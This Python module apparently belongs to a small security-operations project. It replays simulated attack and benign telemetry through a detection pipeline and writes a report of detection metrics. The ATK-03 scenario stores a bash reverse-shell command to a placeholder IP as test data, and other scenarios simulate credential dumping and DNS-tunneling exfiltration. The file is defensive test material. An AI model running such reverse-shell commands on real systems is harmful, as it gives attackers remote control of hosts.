from __future__ import annotations

import json
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from mini_soc.config import Settings
from mini_soc.models import TelemetryEvent, TelemetrySource, utc_now
from mini_soc.playbooks import MiniSocPipeline


@dataclass
class ReplayScenario:
    scenario_id: str
    name: str
    expected_detection: bool
    mitre_tactic: str
    mitre_technique: str
    source: str
    notes: str
    events: list[TelemetryEvent] = field(default_factory=list)


def build_default_scenarios() -> list[ReplayScenario]:
    """Build controlled Atomic Red Team + simulated recon + benign baseline scenarios."""
    attacker_killchain_ip = "198.51.100.42"
    dns_c2_ip = "192.0.2.155"
    ai_recon_ip = "203.0.113.77"
    canary_ip = "198.51.100.99"

    return [
        # --- Attack Scenarios (True Positives) ---
        ReplayScenario(
            scenario_id="ATK-01",
            name="Automated Vulnerability Recon (Nuclei Scanner)",
            expected_detection=True,
            mitre_tactic="Reconnaissance",
            mitre_technique="T1595.002",
            source="suricata",
            notes="Simulated automated scanner probing web endpoints.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.SURICATA,
                    event_type="http_request",
                    hostname="web-dmz-01",
                    src_ip=ai_recon_ip,
                    dst_ip="10.10.0.20",
                    dst_port=80,
                    payload={"uri": "/wp-login.php", "user_agent": "Nuclei - Open-source project"},
                )
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-02",
            name="SSH Brute-Force Burst (Stage 1 of Kill Chain)",
            expected_detection=True,
            mitre_tactic="Credential Access",
            mitre_technique="T1110.001",
            source="wazuh",
            notes="5 rapid SSH authentication failures from external attacker IP.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.WAZUH,
                    event_type="ssh_auth_failure",
                    hostname="app-srv-01",
                    src_ip=attacker_killchain_ip,
                    dst_ip="10.10.0.25",
                    dst_port=22,
                    username="dev_operator",
                )
                for _ in range(5)
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-03",
            name="Interactive Bash Reverse Shell (Stage 2 of Kill Chain)",
            expected_detection=True,
            mitre_tactic="Execution",
            mitre_technique="T1059.004",
            source="auditd",
            notes="Atomic Red Team T1059.004 simulated reverse shell via /dev/tcp.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.AUDITD,
                    event_type="auditd_exec",
                    hostname="app-srv-01",
                    src_ip=attacker_killchain_ip,
                    username="dev_operator",
                    process="/bin/bash",
                    command_line="bash -i >& /dev/tcp/198.51.100.42/4444 0>&1",
                )
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-04",
            name="Linux Credential Dumping (/etc/shadow Read — Stage 3)",
            expected_detection=True,
            mitre_tactic="Credential Access",
            mitre_technique="T1003.008",
            source="auditd",
            notes="Atomic Red Team T1003.008 reading /etc/shadow after initial shell.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.AUDITD,
                    event_type="file_access",
                    hostname="app-srv-01",
                    src_ip=attacker_killchain_ip,
                    username="dev_operator",
                    payload={"path": "/etc/shadow", "audit_key": "cred_shadow_access"},
                )
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-05",
            name="Windows LSASS Memory Access (Sysmon Event ID 10)",
            expected_detection=True,
            mitre_tactic="Credential Access",
            mitre_technique="T1003.001",
            source="sysmon",
            notes="Atomic Red Team T1003.001 simulated procdump targeting lsass.exe.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.SYSMON,
                    event_type="sysmon_process_access",
                    hostname="win-ws-04",
                    src_ip="198.51.100.42",
                    username="jdoe",
                    payload={"target_image": "C:\\Windows\\System32\\lsass.exe"},
                )
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-06",
            name="DNS Tunneling C2 Exfiltration (High-Entropy Subdomain)",
            expected_detection=True,
            mitre_tactic="Command and Control",
            mitre_technique="T1071.004",
            source="suricata",
            notes="Encoded 44-char high-entropy subdomain query to external C2 domain.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.SURICATA,
                    event_type="dns_query",
                    hostname="app-srv-01",
                    src_ip=dns_c2_ip,
                    dst_ip="8.8.8.8",
                    dst_port=53,
                    payload={
                        "query": (
                            "a9f8c7b6e5d41234567890abcdef1928374655ab7c9d"
                            ".c2-exfil.example"
                        )
                    },
                )
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-07",
            name="Unauthorized Cron Persistence Modification",
            expected_detection=True,
            mitre_tactic="Persistence",
            mitre_technique="T1053.003",
            source="auditd",
            notes="Unauthorized user modifying /etc/crontab for persistence.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.AUDITD,
                    event_type="file_access",
                    hostname="app-srv-01",
                    src_ip=attacker_killchain_ip,
                    username="dev_operator",
                    payload={"path": "/etc/crontab", "audit_key": "persist_cron"},
                )
            ],
        ),
        ReplayScenario(
            scenario_id="ATK-08",
            name="Honeytoken Canary Credential Triggered (AI/Human Recon)",
            expected_detection=True,
            mitre_tactic="Credential Access",
            mitre_technique="T1552.001",
            source="honeytoken",
            notes="High-fidelity canary token accessed by external recon IP.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.HONEYTOKEN,
                    event_type="honeytoken_triggered",
                    hostname="decoy-api-01",
                    src_ip=canary_ip,
                    dst_ip="10.10.0.50",
                    payload={"token_id": "ht-aws-prod-canary-01"},
                )
            ],
        ),
        # --- Benign Baseline Scenarios (True Negatives / FP Regression Checks) ---
        ReplayScenario(
            scenario_id="BEN-01",
            name="Authorized Internal Vulnerability Scanner (FP Suppression)",
            expected_detection=False,
            mitre_tactic="Benign Baseline",
            mitre_technique="N/A",
            source="suricata",
            notes="Authorized internal scanner 10.10.0.10 suppressed via allowlist rule 100190.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.SURICATA,
                    event_type="http_request",
                    hostname="web-dmz-01",
                    src_ip="10.10.0.10",
                    dst_ip="10.10.0.20",
                    payload={"uri": "/health", "user_agent": "Nuclei - Internal Security Audit"},
                )
            ],
        ),
        ReplayScenario(
            scenario_id="BEN-02",
            name="Routine System Automation Cron Update (ansible-bot)",
            expected_detection=False,
            mitre_tactic="Benign Baseline",
            mitre_technique="N/A",
            source="auditd",
            notes="Expected maintenance by ansible-bot excluded from cron persistence alert.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.AUDITD,
                    event_type="file_access",
                    hostname="app-srv-01",
                    src_ip="10.10.0.5",
                    username="ansible-bot",
                    payload={"path": "/etc/crontab", "audit_key": "persist_cron"},
                )
            ],
        ),
        ReplayScenario(
            scenario_id="BEN-03",
            name="Standard Corporate & OS DNS Lookups",
            expected_detection=False,
            mitre_tactic="Benign Baseline",
            mitre_technique="N/A",
            source="suricata",
            notes="Normal short/allowlisted DNS queries should not trigger DNS tunneling.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.SURICATA,
                    event_type="dns_query",
                    hostname="win-ws-04",
                    src_ip="10.10.0.30",
                    payload={"query": "update.microsoft.com"},
                ),
                TelemetryEvent(
                    source=TelemetrySource.SURICATA,
                    event_type="dns_query",
                    hostname="win-ws-04",
                    src_ip="10.10.0.30",
                    payload={"query": "api.github.com"},
                ),
            ],
        ),
        ReplayScenario(
            scenario_id="BEN-04",
            name="Normal SSH Typo (2 Failed Attempts Below Threshold)",
            expected_detection=False,
            mitre_tactic="Benign Baseline",
            mitre_technique="N/A",
            source="wazuh",
            notes="2 failed logins within 60s stay below the 5-attempt brute-force threshold.",
            events=[
                TelemetryEvent(
                    source=TelemetrySource.WAZUH,
                    event_type="ssh_auth_failure",
                    hostname="app-srv-01",
                    src_ip="10.10.0.44",
                    username="alice",
                )
                for _ in range(2)
            ],
        ),
    ]


def run_attack_replay(db_path: Path = Path("data/replay_soc.db")) -> dict[str, Any]:
    """Execute all attack + benign replay scenarios and compute SOC effectiveness metrics."""
    if db_path.exists():
        db_path.unlink()

    settings = Settings(db_path=db_path)
    pipeline = MiniSocPipeline(settings=settings)
    scenarios = build_default_scenarios()

    tp = fp = fn = tn = 0
    scenario_results: list[dict[str, Any]] = []
    latencies_ms: list[float] = []
    mttc_samples_ms: list[float] = []

    for scenario in scenarios:
        fired_alerts = []
        fired_incidents = []

        for ev in scenario.events:
            # Stamp event_time right before evaluation to measure realistic processing latency
            ev.timestamp = utc_now()
            alert, incident = pipeline.ingest_event(ev)
            if alert is not None:
                fired_alerts.append(alert)
                latencies_ms.append(alert.latency_ms)
            if incident is not None:
                fired_incidents.append(incident)
                if incident.mttc_ms > 0:
                    mttc_samples_ms.append(incident.mttc_ms)

        detected = len(fired_alerts) > 0
        if scenario.expected_detection and detected:
            outcome = "TP"
            tp += 1
        elif not scenario.expected_detection and not detected:
            outcome = "TN"
            tn += 1
        elif not scenario.expected_detection and detected:
            outcome = "FP"
            fp += 1
        else:
            outcome = "FN"
            fn += 1

        last_alert = fired_alerts[-1] if fired_alerts else None
        scenario_results.append(
            {
                "scenario_id": scenario.scenario_id,
                "name": scenario.name,
                "expected_detection": scenario.expected_detection,
                "detected": detected,
                "outcome": outcome,
                "mitre_tactic": scenario.mitre_tactic,
                "mitre_technique": scenario.mitre_technique,
                "source": scenario.source,
                "rule_id": last_alert.rule_id if last_alert else None,
                "severity": last_alert.severity.value if last_alert else None,
                "latency_ms": last_alert.latency_ms if last_alert else None,
                "enrichment_reputation": (
                    last_alert.enrichment.reputation
                    if last_alert and last_alert.enrichment
                    else None
                ),
                "containment_actions": [
                    f"{a.action_type}:{a.target} ({a.status})"
                    for a in (last_alert.containment_actions if last_alert else [])
                ],
                "notes": scenario.notes,
            }
        )

    precision = tp / (tp + fp) if (tp + fp) else 1.0
    recall = tp / (tp + fn) if (tp + fn) else 1.0
    f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) else 0.0
    fpr = fp / (fp + tn) if (fp + tn) else 0.0
    avg_latency_ms = round(sum(latencies_ms) / len(latencies_ms), 3) if latencies_ms else 0.0
    avg_mttc_ms = (
        round(sum(mttc_samples_ms) / len(mttc_samples_ms), 3)
        if mttc_samples_ms
        else avg_latency_ms
    )

    incidents = pipeline.store.list_incidents(limit=50)
    return {
        "generated_at": utc_now().isoformat(),
        "metrics": {
            "total_scenarios": len(scenarios),
            "true_positives": tp,
            "false_positives": fp,
            "false_negatives": fn,
            "true_negatives": tn,
            "precision": round(precision, 4),
            "recall": round(recall, 4),
            "f1_score": round(f1, 4),
            "false_positive_rate": round(fpr, 4),
            "avg_alert_latency_ms": avg_latency_ms,
            "mttd_ms": avg_latency_ms,
            "mttc_ms": avg_mttc_ms,
        },
        "containment_summary": {
            "blocked_ips": pipeline.store.list_blocked_ips(),
            "disabled_accounts": pipeline.store.list_disabled_accounts(),
            "isolated_hosts": pipeline.store.list_isolated_hosts(),
        },
        "correlated_incidents": [inc.model_dump(mode="json") for inc in incidents],
        "scenarios": scenario_results,
    }


def render_markdown_report(report: dict[str, Any]) -> str:
    """Render a portfolio-ready Detection Effectiveness Report in Markdown."""
    m = report["metrics"]
    containment = report["containment_summary"]
    incidents = report["correlated_incidents"]

    lines = [
        "# Mini-SOC Detection Effectiveness Report",
        "",
        f"**Generated:** `{report['generated_at']}`",
        "",
        "## 1. Executive SOC Metrics",
        "",
        "| Metric | Value |",
        "| :--- | :--- |",
        f"| **Total Scenarios Evaluated** | {m['total_scenarios']} (8 Attacks + 4 Benign) |",
        (
            f"| **True Positives (TP) / False Negatives (FN)** | "
            f"{m['true_positives']} / {m['false_negatives']} |"
        ),
        (
            f"| **True Negatives (TN) / False Positives (FP)** | "
            f"{m['true_negatives']} / {m['false_positives']} |"
        ),
        (
            f"| **Precision / Recall / F1** | "
            f"{m['precision']:.1%} / {m['recall']:.1%} / {m['f1_score']:.1%} |"
        ),
        f"| **False Positive Rate (FPR)** | {m['false_positive_rate']:.1%} |",
        f"| **Mean Alert Latency / MTTD** | {m['mttd_ms']:.2f} ms |",
        f"| **Mean Time to Contain (MTTC)** | {m['mttc_ms']:.2f} ms |",
        "",
        "## 2. MITRE ATT&CK Coverage & Validation Matrix",
        "",
        "| ID | Scenario | MITRE Tactic | Technique | Source | Outcome | Severity | Containment |",
        "| :--- | :--- | :--- | :--- | :--- | :---: | :---: | :--- |",
    ]

    for row in report["scenarios"]:
        actions = ", ".join(row["containment_actions"]) if row["containment_actions"] else "—"
        sev = (row["severity"] or "—").upper()
        lines.append(
            f"| `{row['scenario_id']}` | {row['name']} | {row['mitre_tactic']} | "
            f"`{row['mitre_technique']}` | `{row['source']}` | **{row['outcome']}** | "
            f"{sev} | {actions} |"
        )

    lines.extend(
        [
            "",
            "## 3. Correlated Multi-Stage Incidents",
            "",
        ]
    )
    if incidents:
        for inc in incidents:
            lines.append(
                f"- **`{inc['incident_id']}`** — {inc['title']} | "
                f"Status: `{inc['status']}` | Techniques: `{', '.join(inc['mitre_techniques'])}` | "
                f"MTTD: `{inc['mttd_ms']:.2f} ms` | MTTC: `{inc['mttc_ms']:.2f} ms`"
            )
    else:
        lines.append("- No multi-stage incidents correlated.")

    lines.extend(
        [
            "",
            "## 4. Active Containment Summary",
            "",
            f"- **Blocked IPs ({len(containment['blocked_ips'])}):** "
            + (
                ", ".join(f"`{b['ip']}`" for b in containment["blocked_ips"])
                if containment["blocked_ips"]
                else "None"
            ),
            f"- **Disabled Accounts ({len(containment['disabled_accounts'])}):** "
            + (
                ", ".join(
                    f"`{d['username']}@{d['hostname']}`"
                    for d in containment["disabled_accounts"]
                )
                if containment["disabled_accounts"]
                else "None"
            ),
            f"- **Isolated Hosts ({len(containment['isolated_hosts'])}):** "
            + (
                ", ".join(f"`{h['hostname']}`" for h in containment["isolated_hosts"])
                if containment["isolated_hosts"]
                else "None"
            ),
            "",
            "## 5. False-Positive Tuning Notes",
            "",
            "- **Authorized Internal Scanners (`BEN-01`):** Internal scanner `10.10.0.10` "
            "is suppressed via Wazuh rule `100190` and `MINISOC_AUTHORIZED_SCANNERS`.",
            "- **Automation Accounts (`BEN-02`):** Expected `/etc/crontab` edits by "
            "`ansible-bot`, `systemd-timer`, and `root-maintenance` are filtered.",
            "- **DNS Tunneling Entropy Gate (`BEN-03`):** Requires subdomain length >= 36 "
            "AND Shannon entropy >= 3.5, excluding `.microsoft.com`, `.windowsupdate.com`, "
            "and `.local`.",
            "- **SSH Brute-Force Threshold (`BEN-04`):** Sliding 60s window requires >= 5 "
            "failed attempts from the same IP, ignoring normal human typos.",
            "- **Containment Safety Allowlist:** Loopback, gateways, and protected accounts "
            "(`root`, `Administrator`, `SYSTEM`) are never auto-blocked or disabled; "
            "attempts are logged as `skipped_allowlist`.",
            "",
        ]
    )
    return "\n".join(lines)


def write_reports(report: dict[str, Any], json_out: Path, md_out: Path) -> None:
    json_out.parent.mkdir(parents=True, exist_ok=True)
    md_out.parent.mkdir(parents=True, exist_ok=True)
    json_out.write_text(json.dumps(report, indent=2), encoding="utf-8")
    md_out.write_text(render_markdown_report(report), encoding="utf-8")
